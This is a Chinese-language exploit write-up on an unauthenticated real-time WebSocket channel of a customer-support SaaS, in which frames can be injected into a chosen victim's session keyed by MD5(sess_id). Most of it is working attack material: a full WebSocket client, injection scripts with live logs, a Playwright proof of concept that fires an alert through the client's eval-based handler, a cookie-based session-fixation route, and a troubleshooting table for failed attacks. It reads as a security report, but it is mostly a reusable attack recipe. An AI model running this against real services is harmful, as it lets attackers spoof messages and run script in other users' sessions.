# 客服 SaaS /pusher 实时通道：零鉴权 + 按 MD5(sess_id) 定向帧注入

实测实例：`wss://livechat-api.<brand>.com/pusher?client=js&ver=1.0&sess_id=<MD5(sess_id)>`
（本次目标 host 见 asset_target 字段；正文用占位符）

## 0. 前置条件

1. `/pusher` 公网可达，WebSocket upgrade 正常。
2. 已知**目标会话的 sess_id**（原始值，未哈希）。获取/控制路径：
   - 页面内联脚本直出：`curl -s https://www.<brand>.com/ | grep 'var sess_id'`
   - 该值常由客户端 cookie 决定（本例 `seagm_store_id`，`domain=.<brand>.com`）：
     任一可写该 cookie 的子域响应点（反射型输出未编码、悬空 NS 委派获得的子域等）即可把目标会话键固定成攻击者已知值。
3. 目标处于加载了 `pusher.js` 的页面（`/skin/js/pusher-<hash>.js`）。
4. 执行机必须直连：`curl --noproxy '*'` / `requests(trust_env=False)` / 浏览器 `--no-proxy-server`。平台出口代理会让 WS upgrade 返回空或连接被丢 → 全假阴性。

## 1. 客户端行为（决定帧格式，务必按此构造）

`pusher.js`（从目标站直接抓取，未改动）：

```js
var ws = new WebSocket(ws_server + "?client=js&ver=1.0&sess_id=" + sess_id_hash);

ws.onmessage = function (e) {
  var r = eval("(" + e.data + ")");
  var data = r.Data;
  switch (r.Command) {
    case 'alert':            alert(data); break;          // ← 可见判据
    case 'update_user_balance': break;
    case 'topup_complete':      break;
    case 'keepalive':           break;
    default: // alert(e.data);
  }
};

function send(receiver, html) {
  var m = JSON.stringify({Sender: sess_id_hash, Receiver: $.MD5(receiver),
                          Command: 'update_block',
                          Data: {selector: 'span.user_balance', html: html}});
  ws.send(m);
}
```

要点：
- 握手 query 的 `sess_id` = **MD5(原始 sess_id)**（`sess_id_hash`）。
- 帧里的 `Receiver` **就是连接 query 里的那个 MD5 串**（客户端对原始值做 `$.MD5`，所以自己发的键恰好等于哈希值本身）。
- `Sender` 无校验，任意伪造。

## 2. 最小 WS 客户端（纯标准库，无依赖）

`wsclient.py`：

```python
#!/usr/bin/env python3
# Minimal RFC6455 websocket client (TLS). No external deps.
import socket, ssl, base64, os, hashlib, struct, sys, time, json

GUID = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"

def ws_connect(host, path, port=443, origin=None, extra_headers=None, timeout=12, use_tls=True):
    raw = socket.create_connection((host, port), timeout=timeout)
    if use_tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        raw = ctx.wrap_socket(raw, server_hostname=host)
    raw.settimeout(timeout)
    key = base64.b64encode(os.urandom(16)).decode()
    hdrs = [
        f"GET {path} HTTP/1.1",
        f"Host: {host}",
        "Upgrade: websocket",
        "Connection: Upgrade",
        f"Sec-WebSocket-Key: {key}",
        "Sec-WebSocket-Version: 13",
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    ]
    if origin is not None:
        hdrs.append(f"Origin: {origin}")
    if extra_headers:
        for k, v in extra_headers.items():
            hdrs.append(f"{k}: {v}")
    raw.sendall(("\r\n".join(hdrs) + "\r\n\r\n").encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        chunk = raw.recv(4096)
        if not chunk:
            break
        buf += chunk
    head, _, rest = buf.partition(b"\r\n\r\n")
    status_line = head.split(b"\r\n", 1)[0].decode(errors="replace")
    headers = {}
    for line in head.split(b"\r\n")[1:]:
        if b":" in line:
            k, v = line.split(b":", 1)
            headers[k.strip().decode(errors="replace").lower()] = v.strip().decode(errors="replace")
    return raw, status_line, headers, rest

def _send_frame(sock, opcode, payload):
    if isinstance(payload, str):
        payload = payload.encode()
    fin_op = 0x80 | opcode
    mask = os.urandom(4)
    length = len(payload)
    hdr = bytes([fin_op])
    if length < 126:
        hdr += bytes([0x80 | length])
    elif length < 65536:
        hdr += bytes([0x80 | 126]) + struct.pack("!H", length)
    else:
        hdr += bytes([0x80 | 127]) + struct.pack("!Q", length)
    masked = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
    sock.sendall(hdr + mask + masked)

def send_text(sock, text):
    _send_frame(sock, 0x1, text)

def _recv_exact(sock, n, prebuf=b""):
    data = prebuf
    while len(data) < n:
        chunk = sock.recv(n - len(data))
        if not chunk:
            raise ConnectionError("closed")
        data += chunk
    return data[:n], data[n:]

def recv_frame(sock, prebuf=b""):
    b, prebuf = _recv_exact(sock, 2, prebuf)
    b1, b2 = b[0], b[1]
    opcode = b1 & 0x0f
    masked = b2 & 0x80
    ln = b2 & 0x7f
    if ln == 126:
        ext, prebuf = _recv_exact(sock, 2, prebuf); ln = struct.unpack("!H", ext)[0]
    elif ln == 127:
        ext, prebuf = _recv_exact(sock, 8, prebuf); ln = struct.unpack("!Q", ext)[0]
    mask = b""
    if masked:
        mask, prebuf = _recv_exact(sock, 4, prebuf)
    payload, prebuf = _recv_exact(sock, ln, prebuf)
    if masked:
        payload = bytes(c ^ mask[i % 4] for i, c in enumerate(payload))
    return opcode, payload, prebuf

def recv_text(sock, prebuf=b"", timeout=6):
    """returns (opcode, text, prebuf). Handles ping by ponging. Returns 'TIMEOUT' on empty."""
    sock.settimeout(timeout)
    try:
        while True:
            opcode, payload, prebuf = recv_frame(sock, prebuf)
            if opcode == 0x9:          # ping
                _send_frame(sock, 0xA, payload)
                continue
            if opcode == 0x8:          # close
                return 0x8, payload.decode(errors="replace"), prebuf
            if opcode in (0x1, 0x2):
                return opcode, payload.decode(errors="replace"), prebuf
    except socket.timeout:
        return "TIMEOUT", "", prebuf
    except Exception as e:
        return "ERR", f"{type(e).__name__}:{e}", prebuf
```

## 3. 步进 1 —— 定向投递判据（三连接对照，用原始键最直观）

```python
import sys, json, hashlib, time
sys.path.insert(0, '.')
from wsclient import ws_connect, send_text, recv_text

H = 'livechat-api.<brand>.com'
ids = {'A': 'artxA0001probesession', 'B': 'artxB0002probesession', 'C': 'artxC0003probesession'}
md5 = lambda s: hashlib.md5(s.encode()).hexdigest()
S, R = {}, {}
for k, sid in ids.items():
    s, st, hd, rest = ws_connect(H, '/pusher?client=js&ver=1.0&sess_id=' + sid,
                                 origin='https://www.<brand>.com', timeout=8)
    print('CONN', k, sid, '->', st); S[k], R[k] = s, rest
    op, txt, R[k] = recv_text(s, R[k], timeout=1.2); print(' init', k, op, repr(txt[:60]))

def send(name, msg):
    print('== SEND', name)
    send_text(S['B'], json.dumps(msg)); time.sleep(1.0)
    for k in ('B', 'A', 'C'):
        op, txt, R[k] = recv_text(S[k], R[k], timeout=2.5)
        print('  ', k, op, repr(txt[:180]))

send('raw Receiver=A', {"Sender": md5(ids['B']), "Receiver": ids['A'],
                        "Command": "update_block",
                        "Data": {"selector": "span.user_balance", "html": "ARTX-ROUTE-A"}})
send('raw Receiver=nonexistent', {"Sender": md5(ids['B']), "Receiver": "artxNOPE9999",
                        "Command": "update_block",
                        "Data": {"selector": "span.user_balance", "html": "ARTX-ROUTE-NOPE"}})
send('raw Receiver=C', {"Sender": md5(ids['B']), "Receiver": ids['C'],
                        "Command": "update_block",
                        "Data": {"selector": "span.user_balance", "html": "ARTX-ROUTE-C"}})
```

实际回显（`ws_route2.log`）：

```
CONN A artxAAAA0001probesession -> HTTP/1.1 101 Switching Protocols
CONN B artxBBBB0002probesession -> HTTP/1.1 101 Switching Protocols
CONN C artxCCCC0003probesession -> HTTP/1.1 101 Switching Protocols
== SEND raw Receiver=A
   A 1 '{"Sender":"757f5b9e...","Receiver":"artxAAAA0001probesession","Command":"update_block","Data":{...},"fd":4136986}'
   B TIMEOUT   C TIMEOUT
== SEND raw Receiver=nonexistent
   B 1 '... "Receiver":"artxNOPE9999" ...'      # 无同键连接 → 只回 echo
   A TIMEOUT   C TIMEOUT
== SEND raw Receiver=C
   C 1 '... "Receiver":"artxCCCC0003probesession" ...'
   A TIMEOUT   B TIMEOUT
```

判据：只有 `Receiver` 与某条连接 query 的 `sess_id` **逐字节相同**的那条连接收帧；其它连接超时。这就是「按会话键定向投递」，不是广播，也不是「谁都能收到」。

## 4. 步进 2 —— 真实键 = MD5(原始 sess_id)

```python
H = 'livechat-api.<brand>.com'
X = 'artxVICTIMSESSION0001'          # 受害会话原始 sess_id
Y = 'artxATTACKERSESSION02'          # 攻击者自己的会话
kA = hashlib.md5(X.encode()).hexdigest()

S, R = {}, {}
for nm, sid in (('A', kA), ('B', md5(Y))):
    s, st, hd, rest = ws_connect(H, '/pusher?client=js&ver=1.0&sess_id=' + sid,
                                 origin='https://www.<brand>.com', timeout=8)
    print('CONN', nm, 'sess_id=' + sid, '->', st); S[nm], R[nm] = s, rest
    op, txt, R[nm] = recv_text(s, R[nm], timeout=1.2); print(' init', nm, op, repr(txt[:60]))

msg = {"Sender": md5(Y), "Receiver": kA, "Command": "alert", "Data": "ARTX-PUSHER-ALERT"}
send_text(S['B'], json.dumps(msg)); time.sleep(1.2)
for nm in ('B', 'A'):
    op, txt, R[nm] = recv_text(S[nm], R[nm], timeout=3)
    print(nm, 'recv:', op, repr(txt[:220]))
```

实际回显（`ws_md5key.log`）：

```
CONN A sess_id=514bac858f4175c274e17fcc4879c459 -> HTTP/1.1 101 Switching Protocols
CONN B sess_id=d6505e5b8bfe7b457815aa7bae2b9dbc -> HTTP/1.1 101 Switching Protocols
B recv: TIMEOUT
A recv: 1 '{"Sender":"d6505e5b...","Receiver":"514bac858f...","Command":"alert","Data":"ARTX-PUSHER-ALERT","fd":4138118}'
```

## 5. 步进 3 —— 浏览器闭环（页面 origin 内执行）

`alert_poc.py`：把目标**自身的** `pusher-<hash>.js` 内联进一个本地页面（`ws_server`/`sess_id` 与线上一致），用 Playwright 起 Chromium，攻击连接从 `page.evaluate` 里发帧，监听 `dialog`。

```python
import json, hashlib
from playwright.sync_api import sync_playwright
X = 'artxVICTIMSESSION0001'
k = hashlib.md5(X.encode()).hexdigest()
client = open('pusher-<hash>.js', encoding='utf-8', errors='replace').read()
html = f"""<html><body><span class="user_balance">0.00</span>
<script>var ws_server='wss://livechat-api.<brand>.com/pusher'; var sess_id='{X}'; var sess_id_hash='{k}';</script>
<script>{client}</script></body></html>"""
dialogs = []
args = ['--no-sandbox', '--disable-blink-features=AutomationControlled',
        '--disable-dev-shm-usage', '--no-proxy-server']
with sync_playwright() as p:
    b = p.chromium.launch(headless=True, args=args)
    ctx = b.new_context(ignore_https_errors=True)
    page = ctx.new_page()
    page.on('dialog', lambda d: (dialogs.append((d.type, d.message)),
                                 print('DIALOG', d.type, repr(d.message), flush=True), d.dismiss()))
    page.on('websocket', lambda ws: print('PAGE_WS', ws.url[:120], flush=True))
    page.set_content(html)
    page.wait_for_timeout(3000)
    res = page.evaluate("""async (k) => {
      const ws=new WebSocket('wss://livechat-api.<brand>.com/pusher?client=js&ver=1.0&sess_id=artxATTACKERKEY0001');
      await new Promise((r,j)=>{ws.onopen=r; ws.onerror=()=>j('err'); setTimeout(()=>j('to'),8000);});
      ws.send(JSON.stringify({Sender:'artxSPOOFED',Receiver:k,Command:'alert',Data:'ARTX-POC-ALERT'}));
      await new Promise(r=>setTimeout(r,2500)); ws.close(); return 'sent';
    }""", k)
    print('SEND', res)
    page.wait_for_timeout(1500)
    print('DIALOGS', dialogs)
    b.close()
```

回显：`DIALOG alert 'ARTX-POC-ALERT'`（Playwright dialog 事件真实捕获），`PAGE_WS wss://livechat-api.<brand>.com/pusher?client=js&ver=1.0&sess_id=514bac858f...`。

## 6. 会话键可控面

```bash
curl -s -H 'Cookie: seagm_store_id=ARTXCOOKIESESSION01' https://www.<brand>.com/ | grep 'var sess_id'
# → var sess_id = "ARTXCOOKIESESSION01";   （响应未用 Set-Cookie 覆盖）
# 对照：?PHPSESSID= 被忽略
```

配合任一能写 `domain=.<brand>.com` 的 `seagm_store_id` cookie 的响应点（子域反射型输出未编码页面、悬空 NS 委派子域等），即可把受害会话键固定成攻击者已知值 → 定向投递成立。

## 7. 边界与阴性对照（如实记录）

- 仅取得「匿名向指定会话投递任意 Command 帧 + 页面 alert 执行」；**未取得任何 PII / 订单事件 / 后台权限**。属水平访问控制（实时通道消息注入）缺陷，medium。
- `update_block` 帧能到传输层，但当页客户端为精简版（无 jQuery、无 `$.MD5`、无对应 handler）时被静默丢弃 —— 所以选 `alert` 这种自带 handler 的 Command 做可见判据。
- 同站 `mch` 子站对照（阴性）：`/?r=pusher/auth`、`/?r=pusher/auth&socket_id=1.1&channel_name=private-artx`、`/?r=pusher/zzq9k2m4`、`/pusher/auth?...` 全部 200 / 43775B 登录页；`/pusher.php`、`/js/pusher.js` → 404 / 555B。说明该站没有对外 pusher 面，别把登录页 200 当命中。

## 8. 常见失败原因

| 现象 | 原因 |
|---|---|
| 握手 101 但目标连接收不到帧 | `Receiver` 用了原始 sess_id，而非 MD5(原始值) |
| 全部连接都收不到 | 走了平台代理（WS upgrade 被吞）；必须直连 |
| 帧到达但页面无反应 | 页面客户端无该 Command 的 handler（缺 jQuery/$.MD5）；换 `alert` |
| 只有自己收到 echo | `Receiver` 拼错/目标会话键不可控（未知 MD5），说明未命中该会话 |
| 连接被回 200 登录页 | 打错了站点（如 mch 类子站），该站未部署 /pusher |
